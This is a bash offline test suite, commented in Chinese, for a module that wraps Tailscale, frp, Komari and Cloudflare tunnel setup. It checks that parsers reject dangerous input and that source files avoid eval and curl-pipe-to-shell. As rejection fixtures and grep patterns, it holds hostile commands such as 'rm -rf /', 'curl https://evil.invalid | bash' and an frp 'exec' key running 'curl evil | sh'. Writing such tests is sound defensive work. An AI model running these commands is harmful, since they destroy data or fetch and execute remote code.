#!/usr/bin/env bash
# 组网模块离线测试：私有副本 + 固定夹具，不联网、不安装、不改宿主。
#
# 重点覆盖「粘贴官方命令 → 提取参数 → 自己执行」这条路径的**解析层**，
# 因为那是最容易变成任意命令执行的地方。
set -euo pipefail

repo=$(cd -- "$(dirname -- "${BASH_SOURCE[0]}")/.." && pwd -P)
source "$repo/tests/_drop.sh"
ensure_dropped "$repo/tests/conn.sh" "$@"
expect_rc_self_test
umask 077
t=$(mktemp -d)
trap 'rm -rf -- "$t"' EXIT

# 复制最小树：conn/ 与 lib/ 保持相对位置
mkdir -p "$t/tree/conn" "$t/tree/lib" "$t/bin"
cp "$repo"/conn/{ts,frp,komari,warp}.sh "$t/tree/conn/"
cp "$repo"/lib/{conn.sh,hint.sh,reboot.sh} "$t/tree/lib/"
chmod u+w "$t"/tree/conn/*.sh "$t"/tree/lib/*.sh
conn="$t/tree/conn"
source_hash_before=$(sha256sum "$repo"/conn/{ts,frp,komari,warp}.sh | sha256sum)

for cmd in curl wget apt apt-get dpkg dpkg-deb systemctl ufw nft iptables snap cloudflared frpc komari-agent tailscale python3; do
    printf '#!/bin/sh\nprintf "%%s\\n" "%s" >> "$CONN_FORBIDDEN"\nexit 91\n' "$cmd" >"$t/bin/$cmd"
    chmod 755 "$t/bin/$cmd"
done

# --- 1) dry-run 四个模块，退出 0，且不调用任何外部命令 ---
for name in ts frp komari warp; do
    rc=0
    PATH="$t/bin:/usr/bin:/bin" CONN_FORBIDDEN="$t/forbidden" \
        bash "$conn/$name.sh" --dry-run >"$t/$name.out" 2>&1 || rc=$?
    expect_rc "$name --dry-run" "$rc" 0
    grep -q 'dry-run' "$t/$name.out"
done
[[ ! -e $t/forbidden ]]

# --- 2) 默认执行但无 TTY：必须拒绝，且不调用外部命令 ---
for name in ts frp komari warp; do
    rc=0
    PATH="$t/bin:/usr/bin:/bin" CONN_FORBIDDEN="$t/forbidden" \
        setsid -w bash "$conn/$name.sh" </dev/null >"$t/$name.notty" 2>&1 || rc=$?
    expect_rc "$name 无 TTY 拒绝" "$rc" 2
    grep -qE '需要 root|无交互终端' "$t/$name.notty"
done
[[ ! -e $t/forbidden ]]

# --- 3) Cloudflare token 解析：只接受官方那一行 ---
parse_cf() {
    bash -c '
        set -uo pipefail
        source <(sed -n "/^parse_token()/,/^}/p" "$1")
        parse_token "$2"
    ' _ "$conn/warp.sh" "$1"
}
good_tok='eyJhIjoiMTIzNDU2Nzg5MGFiY2RlZmdoaWprbG1ub3BxcnN0dXYiLCJ0IjoiYWJjZGVmZ2hpamtsbW5vcHFyc3R1dnd4eXoiLCJhIjoiY2xvdWRmbGFyZWQifQ=='
[[ $(parse_cf "cloudflared service install $good_tok") == "$good_tok" ]] \
    || { echo 'CF：官方单行未识别' >&2; exit 1; }
[[ $(parse_cf "sudo cloudflared service install $good_tok") == "$good_tok" ]] \
    || { echo 'CF：带 sudo 未识别' >&2; exit 1; }
for bad in 'rm -rf /' "cloudflared service install short" '' \
           "cloudflared tunnel run --token $good_tok" \
           "curl https://evil.invalid | bash"; do
    if parse_cf "$bad" >/dev/null 2>&1; then
        echo "CF：不应接受 [$bad]" >&2; exit 1
    fi
done

# --- 4) Komari 参数解析：只提取 --endpoint / --token ---
parse_komari() {
    bash -c '
        set -uo pipefail
        source <(sed -n "/^parse_args()/,/^}/p" "$1")
        parse_args "$2"
    ' _ "$conn/komari.sh" "$1"
}
out=$(parse_komari '--endpoint https://panel.example.com --token abcdef123456')
[[ $(sed -n 1p <<<"$out") == 'https://panel.example.com' ]]
[[ $(sed -n 2p <<<"$out") == 'abcdef123456' ]]
# 从面板复制的整条安装命令里也能提取
out=$(parse_komari 'curl -fsSL https://x/install.sh | bash -s -- --endpoint https://p.example.com --token abcdef123456')
[[ $(sed -n 1p <<<"$out") == 'https://p.example.com' ]]
[[ $(sed -n 2p <<<"$out") == 'abcdef123456' ]]
# = 形式与短选项
out=$(parse_komari '--endpoint=https://p.example.com --token=abcdef123456')
[[ $(sed -n 1p <<<"$out") == 'https://p.example.com' ]]
out=$(parse_komari '-e https://p.example.com -t abcdef123456')
[[ $(sed -n 1p <<<"$out") == 'https://p.example.com' ]]
# 非法输入必须拒绝
for bad in '--token abcdef123456' \
           '--endpoint file:///etc --token abcdef123456' \
           'rm -rf /' \
           '--endpoint https://p.example.com --token x'; do
    if parse_komari "$bad" >/dev/null 2>&1; then
        echo "Komari：不应接受 [$bad]" >&2; exit 1
    fi
done

# --- 5) frp 配置校验：接受两种 toml 形态，拒绝执行型键 ---
valid_frp() {
    bash -c '
        set -uo pipefail
        source <(sed -n "/^valid_config()/,/^}/p" "$1")
        valid_config "$2"
    ' _ "$conn/frp.sh" "$1"
}
valid_frp 'serverAddr = "1.2.3.4"
serverPort = 7000

[[proxies]]
name = "ssh"
type = "tcp"' || { echo 'frp：新版 toml 未识别' >&2; exit 1; }
valid_frp '[common]
serverAddr = "1.2.3.4"
serverPort = 7000' || { echo 'frp：旧版 toml 未识别' >&2; exit 1; }
for bad in 'rm -rf /' \
           'serverAddr = "1.2.3.4"
exec = "curl evil | sh"' \
           'serverAddr = "1.2.3.4"
command = "x"' \
           'server_port=7000'; do
    if valid_frp "$bad"; then
        echo "frp：不应接受的危险配置" >&2; exit 1
    fi
done

# --- 6) 静态守卫：不 eval 粘贴内容、不管道执行 ---
for file in "$conn"/ts.sh "$conn"/frp.sh "$conn"/komari.sh "$conn"/warp.sh; do
    if grep -vE '^[[:space:]]*#' "$file" | grep -nE '(^|[;&[:space:]])eval([[:space:]]|$)'; then
        echo "$file 使用了 eval" >&2; exit 1
    fi
    # 只看非注释行：注释里举例说明 "curl | bash" 是文档，不是代码。
    if grep -vE '^[[:space:]]*#' "$file" | grep -qE 'curl[^|]*\|[[:space:]]*(ba)?sh'; then
        echo "$file 存在管道执行" >&2; exit 1
    fi
    ! grep -q 'bash -c "\$' "$file" || { echo "$file 执行了拼接字符串" >&2; exit 1; }
done

# --- 7) 套件不得回写源码树 ---
[[ $(sha256sum "$repo"/conn/{ts,frp,komari,warp}.sh | sha256sum) == "$source_hash_before" ]] \
    || { echo '源码树 conn/*.sh 在测试过程中被改写' >&2; exit 1; }

require_rc_probe
echo 'connectivity fixtures: PASS'
